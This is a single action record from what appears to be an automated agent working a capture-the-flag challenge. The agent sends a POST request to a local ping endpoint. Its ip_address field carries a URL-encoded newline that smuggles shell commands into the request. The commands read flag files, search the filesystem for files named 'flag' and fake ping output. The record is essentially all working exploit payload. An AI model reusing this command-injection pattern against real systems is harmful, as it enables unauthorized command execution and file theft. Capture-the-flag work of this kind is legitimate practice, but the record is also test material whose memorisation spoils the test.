# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect 200 with flag or file listing in h1/pre if newline injection executes shell commands","directly_call_identifier":"exploit_newline_rce_find_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1%0acat /flag* /app/flag* /tmp/flag* /home/*/flag* 2\u003e/dev/null; find / -maxdepth 3 -name '*flag*' -type f 2\u003e/dev/null | head -5; echo 2 packets transmitted, 2 received, 0%25 packet loss","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|CTF|/flag|FOUND","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"craft_exploit_payload","op":"doing"},{"id":"extract_flag","op":"doing"}]}
```

